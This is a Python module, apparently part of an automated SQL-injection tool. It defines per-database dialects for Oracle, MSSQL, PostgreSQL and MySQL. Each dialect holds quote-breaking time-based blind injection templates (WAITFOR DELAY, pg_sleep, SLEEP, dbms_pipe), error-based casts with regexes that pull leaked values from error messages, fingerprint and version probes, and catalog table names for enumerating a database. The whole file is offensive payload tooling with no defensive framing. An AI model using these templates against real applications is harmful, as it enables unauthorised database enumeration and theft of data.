from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True)
class Dialect:
    name: str
    ascii: str
    length: str
    concat_tmpl: str
    substr: str
    comment: str
    version: str | None
    tables_table: str | None
    columns_table: str | None
    from_dual: str
    error_expr: str
    error_cast: str | None
    leak_re: str | None
    time_tmpl: str
    fingerprint: str | None

    def concat(self, *parts: str) -> str:
        it = iter(parts)
        expr = next(it)
        for part in it:
            expr = self.concat_tmpl.format(a=expr, b=part)
        return expr


ORACLE = Dialect(
    name="oracle",
    ascii="ASCII",
    length="LENGTH",
    concat_tmpl="{a}||{b}",
    substr="SUBSTR",
    comment="--",
    version="(SELECT banner FROM v$version WHERE rownum=1)",
    tables_table="all_tables",
    columns_table="all_tab_columns",
    from_dual=" FROM dual",
    error_expr="TO_CHAR(1/0)",
    error_cast=None,
    leak_re=None,
    time_tmpl="'||(SELECT CASE WHEN ({cond}) THEN dbms_pipe.receive_message(('a'),{n}) ELSE NULL END FROM dual)",
    fingerprint="(SELECT 1 FROM v$version WHERE ROWNUM=1)={v}",
)

MSSQL = Dialect(
    name="mssql",
    ascii="ASCII",
    length="LEN",
    concat_tmpl="{a}+{b}",
    substr="SUBSTRING",
    comment="--",
    version="@@version",
    tables_table="information_schema.tables",
    columns_table="information_schema.columns",
    from_dual="",
    error_expr="CAST(1/0 AS VARCHAR)",
    error_cast="CAST(({expr}) AS int)",
    leak_re=r"converting the \w+ value '([^']*)' to data type",
    time_tmpl="';IF ({cond}) WAITFOR DELAY '0:0:{n}'",
    fingerprint="(SELECT CASE WHEN @@version LIKE '%Microsoft%' THEN 1 ELSE 0 END)={v}",
)

POSTGRES = Dialect(
    name="postgres",
    ascii="ASCII",
    length="LENGTH",
    concat_tmpl="{a}||{b}",
    substr="SUBSTR",
    comment="--",
    version="version()",
    tables_table="information_schema.tables",
    columns_table="information_schema.columns",
    from_dual="",
    error_expr="CAST(1/0 AS TEXT)",
    error_cast="CAST(({expr}) AS int)",
    leak_re=r'invalid input syntax for type \w+: "([^"]*)"',
    time_tmpl="';SELECT CASE WHEN ({cond}) THEN pg_sleep({n}) ELSE pg_sleep(0) END",
    fingerprint="(SELECT CASE WHEN version() LIKE '%PostgreSQL%' THEN 1 ELSE 0 END)={v}",
)

MYSQL = Dialect(
    name="mysql",
    ascii="ASCII",
    length="LENGTH",
    concat_tmpl="CONCAT({a},{b})",
    substr="SUBSTRING",
    comment="-- ",
    version="@@version",
    tables_table="information_schema.tables",
    columns_table="information_schema.columns",
    from_dual="",
    error_expr="(SELECT 1 UNION SELECT 2)",
    error_cast=None,
    leak_re=None,
    time_tmpl="' AND IF(({cond}),SLEEP({n}),0)",
    fingerprint="(SELECT CASE WHEN @@version_comment LIKE '%' THEN 1 ELSE 0 END)={v}",
)

BY_NAME = {d.name: d for d in (ORACLE, MSSQL, POSTGRES, MYSQL)}
CANDIDATES = [ORACLE, MSSQL, POSTGRES, MYSQL]
